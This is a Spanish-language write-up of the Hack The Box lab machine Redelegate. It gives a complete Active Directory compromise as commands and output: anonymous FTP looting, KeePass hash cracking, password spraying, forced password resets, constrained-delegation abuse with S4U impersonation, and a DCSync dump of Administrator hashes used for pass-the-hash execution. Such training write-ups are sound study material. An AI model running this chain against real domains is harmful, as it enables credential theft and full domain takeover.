---
creator: nohh022
pubDatetime: 2026-12-22T01:00:00Z
title: Redelegate HTB
slug: redelegate-htb
platform: HTB
ogImage: ../../assets/images/htb/redelegate/redelegate.jpg
featured: true
tags:
  - windows server 
  - active directory
  - bloodhound
  - delegation
  - dcsync
description:
  Write up de la máquina Redelegate de la plataforma Hack The Box (HTB)
---

![logo](../../assets/images/htb/redelegate/redelegate.jpg)

## Table of contents

## Enumeración

La máquina Redelegate tiene la ip **10.129.4.113**  

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn 10.129.4.113

PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 10-20-24  12:11AM                  434 CyberAudit.txt
| 10-20-24  04:14AM                 2622 Shared.kdbx
|_10-20-24  12:26AM                  580 TrainingAgenda.txt
| ftp-syst: 
|_  SYST: Windows_NT
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 20XX-XX-XX XX:XX:XXZ)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info: 
|   10.129.4.113:1433: 
|     Target_Name: REDELEGATE
|     NetBIOS_Domain_Name: REDELEGATE
|     NetBIOS_Computer_Name: DC
|     DNS_Domain_Name: redelegate.vl
|     DNS_Computer_Name: dc.redelegate.vl
|     DNS_Tree_Name: redelegate.vl
|_    Product_Version: 10.0.20348
| ms-sql-info: 
|   10.129.4.113:1433: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 1433
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; -XhXXmXXs from scanner time.
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=dc.redelegate.vl
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
| rdp-ntlm-info: 
|   Target_Name: REDELEGATE
|   NetBIOS_Domain_Name: REDELEGATE
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: redelegate.vl
|   DNS_Computer_Name: dc.redelegate.vl
|   DNS_Tree_Name: redelegate.vl
|   Product_Version: 10.0.20348
|_  System_Time: 20XX-XX-XXTXX:XX:XX+00:00
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; -XXhXXmXXs from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49932/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000.00; RTM
| ms-sql-ntlm-info: 
|   10.129.4.113:49932: 
|     Target_Name: REDELEGATE
|     NetBIOS_Domain_Name: REDELEGATE
|     NetBIOS_Computer_Name: DC
|     DNS_Domain_Name: redelegate.vl
|     DNS_Computer_Name: dc.redelegate.vl
|     DNS_Tree_Name: redelegate.vl
|_    Product_Version: 10.0.20348
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Not valid before: 20XX-XX-XXTXX:XX:XX
|_Not valid after:  20XX-XX-XXTXX:XX:XX
| ms-sql-info: 
|   10.129.4.113:49932: 
|     Version: 
|       name: Microsoft SQL Server 2019 RTM
|       number: 15.00.2000.00
|       Product: Microsoft SQL Server 2019
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 49932
|_ssl-date: 20XX-XX-XXTXX:XX:XX+00:00; -1h00m00s from scanner time.

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: -1h00m00s, deviation: 0s, median: -1h00m00s
| smb2-time: 
|   date: 20XX-XX-XXTXX:XX:XXhXXmXXs
|_  start_date: N/A
```

### Sincronización horario Windows Server

En el análisis de **nmap** observamos un **clock-skew**, es decir, hay un desfase entre la hora del Windows Server y la de nuestra máquina. Para solucionarlo, deshabilitamos la sincronización automática con **timedatectl** y sincronizamos la hora con el Windows Server mediante **rdate**.

```bash
sudo timedatectl set-ntp off
sudo rdate -n 10.129.4.113
```


### Generarión archivo hosts

Comenzamos generando el archivo con los dominios que posee la máquina mediante **NetExec**.

```bash
nxc smb 10.129.4.113 --generate-hosts-file hosts.txt
```

Esto nos genera el archivo hosts.txt que contiene:

```txt
10.129.4.113  DC.redelegate.vl redelegate.vl DC
```

Agregamos el contenido de ese archivo a nuestro **/etc/hosts**

```bash
cat hosts.txt | tee -a /etc/hosts
```

### FTP

El análisis de **nmap** nos indica que el servicio **FTP** tiene habilitada la sesión del usuario anonymous, así que, nos conectamos como **anonymous**.

```bash 
ftp -a redelegate.vl

220 Microsoft FTP Service
331 Anonymous access allowed, send identity (e-mail name) as password.
230 User logged in.
Remote system type is Windows_NT.
ftp> ls
229 Entering Extended Passive Mode (|||59600|)
125 Data connection already open; Transfer starting.
10-20-24  12:11AM                  434 CyberAudit.txt
10-20-24  04:14AM                 2622 Shared.kdbx
10-20-24  12:26AM                  580 TrainingAgenda.txt
226 Transfer complete.
ftp> binary
200 Type set to I.
ftp> mget *
```

Encontramos dos archivos de texto y un archivo de **keepass** (**.kdbx**). Descargamos los archivos a nuestro equipo empleando el modo **binary**, ya que, de no hacerlo el archivo **kdbx** se corromperá.

El archivo **CyberAudit.txt** contiene una serie de actividades y recomendaciones provenientes de una auditoría de seguridad:

```
OCTOBER 2024 AUDIT FINDINGS

[!] CyberSecurity Audit findings:

1) Weak User Passwords
2) Excessive Privilege assigned to users
3) Unused Active Directory objects
4) Dangerous Active Directory ACLs

[*] Remediation steps:

1) Prompt users to change their passwords: DONE
2) Check privileges for all users and remove high privileges: DONE
3) Remove unused objects in the domain: IN PROGRESS
4) Recheck ACLs: IN PROGRESS
```


El archivo **TrainingAgenda.txt** indica un itinerario de unas sesiones sobre ciberseguridad.

```
EMPLOYEE CYBER AWARENESS TRAINING AGENDA (OCTOBER 2024)

Friday 4th October  | 14.30 - 16.30 - 53 attendees
"Don't take the bait" - How to better understand phishing emails and what to do when you see one


Friday 11th October | 15.30 - 17.30 - 61 attendees
"Social Media and their dangers" - What happens to what you post online?


Friday 18th October | 11.30 - 13.30 - 7 attendees
"Weak Passwords" - Why "SeasonYear!" is not a good password 


Friday 25th October | 9.30 - 12.30 - 29 attendees
"What now?" - Consequences of a cyber attack and how to mitigate them 
```

En este último archivo tenemos un apartado interesante, hay una actividad que informa sobre no utilizar como contraseña **SeasonYear!**.

El archivo de **keepass** posee una contraseña, así que, generamos su hash compatible con **John The Ripper** para tratar de averiguarla.

```bash
keepass2john Shared.kdbx > keepass-hash.txt
``` 

Tras probar **John** con el diccionario **rockyou** no conseguimos nada. Por lo que, vamos a crear una lista de contraseña empleando el formato que indicaba el archivo **TrainingAgenda.txt**. 

Ya que la máquina se publicó en el año 2025, vamos a emplear ese año y el anterior.

```
Spring2025!
Summer2025!
Autumn2025!
Winter2025!
Fall2025!
Spring2024!
Summer2024!
Autumn2024!
Winter2024!
Fall2024!
```


```bash
john keepass-hash.txt --wordlist=passwords.txt

Fall2024!        (Shared)     
```

Abrimos el archivo Shared.kdbx con la contraseña **Fall2024!**.

```bash
keepassxc Shared.kdbx
```

![keepass-password](../../assets/images/htb/redelegate/keepass-password.jpg)

Encontramos varios usuarios con sus respectivas contraseñas, entre las cuales tenemos la del usuario **SQLGuest**.

![sql-password-keepass](../../assets/images/htb/redelegate/sql-password-keepass.jpg)

### Samba

Vamos a emplear al usuario **SQLGuest** para enumerar a los usuarios del sistema.

```bash
nxc mssql redelegate.vl -u 'sqlguest' -p 'zDPBpaF4FywlqIv11vii' --local-auth --rid-brute
MSSQL       10.129.4.123    1433   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:redelegate.vl) (EncryptionReq:False)
MSSQL       10.129.4.123    1433   DC               [+] DC\sqlguest:zDPBpaF4FywlqIv11vii 
MSSQL       10.129.4.123    1433   DC               498: REDELEGATE\Enterprise Read-only Domain Controllers
MSSQL       10.129.4.123    1433   DC               500: WIN-Q13O908QBPG\Administrator
MSSQL       10.129.4.123    1433   DC               501: REDELEGATE\Guest
MSSQL       10.129.4.123    1433   DC               502: REDELEGATE\krbtgt
MSSQL       10.129.4.123    1433   DC               512: REDELEGATE\Domain Admins
MSSQL       10.129.4.123    1433   DC               513: REDELEGATE\Domain Users
MSSQL       10.129.4.123    1433   DC               514: REDELEGATE\Domain Guests
MSSQL       10.129.4.123    1433   DC               515: REDELEGATE\Domain Computers
MSSQL       10.129.4.123    1433   DC               516: REDELEGATE\Domain Controllers
MSSQL       10.129.4.123    1433   DC               517: REDELEGATE\Cert Publishers
MSSQL       10.129.4.123    1433   DC               518: REDELEGATE\Schema Admins
MSSQL       10.129.4.123    1433   DC               519: REDELEGATE\Enterprise Admins
MSSQL       10.129.4.123    1433   DC               520: REDELEGATE\Group Policy Creator Owners
MSSQL       10.129.4.123    1433   DC               521: REDELEGATE\Read-only Domain Controllers
MSSQL       10.129.4.123    1433   DC               522: REDELEGATE\Cloneable Domain Controllers
MSSQL       10.129.4.123    1433   DC               525: REDELEGATE\Protected Users
MSSQL       10.129.4.123    1433   DC               526: REDELEGATE\Key Admins
MSSQL       10.129.4.123    1433   DC               527: REDELEGATE\Enterprise Key Admins
MSSQL       10.129.4.123    1433   DC               553: REDELEGATE\RAS and IAS Servers
MSSQL       10.129.4.123    1433   DC               571: REDELEGATE\Allowed RODC Password Replication Group
MSSQL       10.129.4.123    1433   DC               572: REDELEGATE\Denied RODC Password Replication Group
MSSQL       10.129.4.123    1433   DC               1000: REDELEGATE\SQLServer2005SQLBrowserUser$WIN-Q13O908QBPG
MSSQL       10.129.4.123    1433   DC               1002: REDELEGATE\DC$
MSSQL       10.129.4.123    1433   DC               1103: REDELEGATE\FS01$
MSSQL       10.129.4.123    1433   DC               1104: REDELEGATE\Christine.Flanders
MSSQL       10.129.4.123    1433   DC               1105: REDELEGATE\Marie.Curie
MSSQL       10.129.4.123    1433   DC               1106: REDELEGATE\Helen.Frost
MSSQL       10.129.4.123    1433   DC               1107: REDELEGATE\Michael.Pontiac
MSSQL       10.129.4.123    1433   DC               1108: REDELEGATE\Mallory.Roberts
MSSQL       10.129.4.123    1433   DC               1109: REDELEGATE\James.Dinkleberg
MSSQL       10.129.4.123    1433   DC               1112: REDELEGATE\Helpdesk
MSSQL       10.129.4.123    1433   DC               1113: REDELEGATE\IT
MSSQL       10.129.4.123    1433   DC               1114: REDELEGATE\Finance
MSSQL       10.129.4.123    1433   DC               1115: REDELEGATE\DnsAdmins
MSSQL       10.129.4.123    1433   DC               1116: REDELEGATE\DnsUpdateProxy
MSSQL       10.129.4.123    1433   DC               1117: REDELEGATE\Ryan.Cooper
MSSQL       10.129.4.123    1433   DC               1119: REDELEGATE\sql_svc
```

Averiguamos tanto usuarios como grupos, pero únicamente guardamos a los usuarios en un archivo.

```bash
Christine.Flanders
Marie.Curie
Helen.Frost
Michael.Pontiac
Mallory.Roberts
James.Dinkleberg
Ryan.Cooper
sql_svc
```

## Explotación
### Password Spraying Attack

Realizamos un **password spraying attack** con las cuentas de usuario obtenidas y las contraseñas generadas a partir de la información del archivo **TrainingAgenda.txt**.

```bash
nxc smb redelegate.vl -u users.txt -p passwords.txt | grep -vE 'FAILURE|RESTRICTION'                                       8s
SMB                      10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB                      10.129.4.123    445    DC               [+] redelegate.vl\Marie.Curie:Fall2024! 
```

Conseguimos las credenciales del usuario **Marie.Curie**.

```bash
nxc smb redelegate.vl -u Marie.Curie -p 'Fall2024!'
SMB         10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.4.123    445    DC               [+] redelegate.vl\Marie.Curie:Fall2024!
```

### BloodHound

Vamos a utilizar **bloodhound-python** para obtener información sobre las estructura del **Active Directory** (**AD**).

```bash
bloodhound-python -d 'redelegate.vl' -u 'Marie.Curie' -p 'Fall2024!' -ns 10.129.4.123 -c all --zip
```

Revisando **BloodHound** observamos:
- **Marie.Curie** es miembro del grupo **HelpDesk** que posee el permiso **ForceChangePassword** sobre **Helen.Frost**.
- **Helen.Frots** es miembro del grupo **IT** que dispone del permiso **GenericAll** sobre la cuenta de equipo **FS01$**.
 
![bloodhound](../../assets/images/htb/redelegate/bloodhound.jpg)

## Movimiento Lateral 
### Marie.Curie -> Helen.Frost (ForceChangePassword)

Abusamos del permiso **ForceChangePassword** para modificar la contraseña del usuario **Helen.Frost**.

```bash
bloodyad --host '10.129.4.123' -d 'redelegate.vl' -u 'Marie.Curie' -p 'Fall2024!' set password 'Helen.Frost' 'Fall2024!'
```

Comprobamos la validez de la nueva contraseña.

```bash
nxc smb redelegate.vl -u Helen.Frost -p 'Fall2024!'
SMB         10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.4.123    445    DC               [+] redelegate.vl\Helen.Frost:Fall2024! 

nxc winrm redelegate.vl -u Helen.Frost -p 'Fall2024!'
WINRM       10.129.4.123    5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:redelegate.vl) 
WINRM       10.129.4.123    5985   DC               [+] redelegate.vl\Helen.Frost:Fall2024! (Pwn3d!)
```

Accedemos al servicio **Winrm** utilizando las nuevas credenciales de **Helen.Frost**.

```bash
evil-winrm-py -i redelegate.vl -u Helen.Frost -p 'Fall2024!'

PS C:\Users\Helen.Frost\Documents> dir ..\Desktop

    Directory: C:\Users\Helen.Frost\Desktop
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        XX/XX/20XX   XX:XX AM             34 user.txt
```

## Escalada de Privilegios 
### FS01$ (GenericAll)

Como hemos visto, **Helen.Frost** posee eL permiso **GenericAll**, que le proporciona un control total sobre dicho objeto, sobre la cuenta de equipo **FS01$**. Por lo tanto, modificamos la contraseña de dicha cuenta.

```bash
bloodyad --host '10.129.4.123' -d 'redelegate.vl' -u 'Helen.Frost' -p 'Fall2024!' set password 'FS01$' 'Fall2024!'
```

Verificamos si el cambio se ha realizado correctamente.

```bash
nxc smb redelegate.vl -u 'FS01$' -p 'Fall2024!'
SMB         10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.4.123    445    DC               [+] redelegate.vl\FS01$:Fall2024! 
```


### Administrator (Kerberos Constrained Delegation & DCSync)

Revisamos los privilegios que posee el usuario **Helen.Frost**.

```powershell
PS C:\Users\Helen.Frost\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                                                    State
============================= ============================================================== =======
SeMachineAccountPrivilege     Add workstations to domain                                     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                                       Enabled
SeEnableDelegationPrivilege   Enable computer and user accounts to be trusted for delegation Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set                                 Enabled
```

Este usuario posee habilitado el privilegio **SeEnableDelegationPrivilege**.

```bash
nxc ldap redelegate.vl -u Helen.Frost -p 'Fall2024!' -M maq
LDAP        10.129.4.123    389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:redelegate.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.4.123    389    DC               [+] redelegate.vl\Helen.Frost:Fall2024! 
MAQ         10.129.4.123    389    DC               [*] Getting the MachineAccountQuota
MAQ         10.129.4.123    389    DC               MachineAccountQuota: 0
```

El privilegio **SeEnableDelegationPrivilege** permite configurar cuentas de usuario o equipos como cuentas de confianza para la delegación en **AD**. 

Para ello, primero configuramos **Kerberos Constrained Delegation** (**KCD**) con **Protocol Transition**, habilitando la opción **TrustedToAuthForDelegation** sobre la cuenta de equipo **FS01$**.


```powershell
PS C:\Users\Helen.Frost> Set-ADAccountControl -Identity "FS01$" -TrustedToAuthForDelegation $True
```

A continuación, especificamos los servicios de destino a los que se permitirá delegar mediante el atributo **msDS-AllowedToDelegateTo**. En este caso, indicamos que la cuenta **FS01$** podrá delegar hacia el servicio **LDAP** del domain controller **DC.redelegate.vl**.

```powershell
PS C:\Users\Helen.Frost> Set-ADObject -Identity "CN=FS01,CN=Computers,DC=REDELEGATE,DC=VL" -Add @{"msDS-AllowedToDelegateTo" = "ldap/DC.redelegate.vl"}
```

Una vez configurada la delegación, podemos emplear la cuenta de equipo **FS01$** para solicitar un **Service Ticket** (**TGS**) de **Kerberos** para el servicio **LDAP** que hemos configurado como destino de la delegación.

```bash
impacket-getST 'redelegate.vl/FS01$:Fall2024!' -spn 'ldap/DC.redelegate.vl' -impersonate DC

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating DC
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in DC@ldap_DC.redelegate.vl@REDELEGATE.VL.ccache
```

Guardamos el **TGS** en una variable de entorno.

```bash
export KRB5CCNAME="$(pwd)/DC@ldap_DC.redelegate.vl@REDELEGATE.VL.ccache"
```

Comprobamos que se ha guardado correctamente.

```bash
klist

Ticket cache: FILE:/home/kali/Desktop/Redelegate/DC@ldap_DC.redelegate.vl@REDELEGATE.VL.ccache
Default principal: DC@redelegate.vl
```

Por último, realizamos un **DCSync Attack**, que consiste en abusar de los permisos de replicación de **AD** para solicitar credenciales al **DC**. De esta forma, obtenemos el **NTLM Hash** del usuario **Administrator**.

```bash
impacket-secretsdump -k -no-pass 'DC.redelegate.vl' -just-dc-user Administrator

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ec17f7a2a4d96e177bfd101b94ffc0a7:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:db3a850aa5ede4cfacb57490d9b789b1ca0802ae11e09db5f117c1a8d1ccd173
Administrator:aes128-cts-hmac-sha1-96:b4fb863396f4c7a91c49ba0c0637a3ac
Administrator:des-cbc-md5:102f86737c3e9b2f
[*] Cleaning up... 
```

Comprobamos la validez del **NTLM hash** mediante un **Pass The Hash** (**PtH**).

```bash
nxc smb redelegate.vl -u Administrator -H 'ec17f7a2a4d96e177bfd101b94ffc0a7'
SMB         10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.4.123    445    DC               [+] redelegate.vl\Administrator:ec17f7a2a4d96e177bfd101b94ffc0a7 (Pwn3d!)
```

El **NTLM Hash** es válido, así que, ejecutamos comandos como el usuario **Administrator**.

```bash
nxc smb redelegate.vl -u Administrator -H 'ec17f7a2a4d96e177bfd101b94ffc0a7' -x 'dir C:\Users\Administrator\Desktop'
SMB         10.129.4.123    445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:redelegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.4.123    445    DC               [+] redelegate.vl\Administrator:ec17f7a2a4d96e177bfd101b94ffc0a7 (Pwn3d!)
SMB         10.129.4.123    445    DC               [+] Executed command via wmiexec
SMB         10.129.4.123    445    DC                Directory of C:\Users\Administrator\Desktop
SMB         10.129.4.123    445    DC               10/30/2024  08:03 AM    <DIR>          .
SMB         10.129.4.123    445    DC               10/20/2024  07:05 AM    <DIR>          ..
SMB         10.129.4.123    445    DC               XX/XX/20XX  XX:XX AM                34 root.txt
```
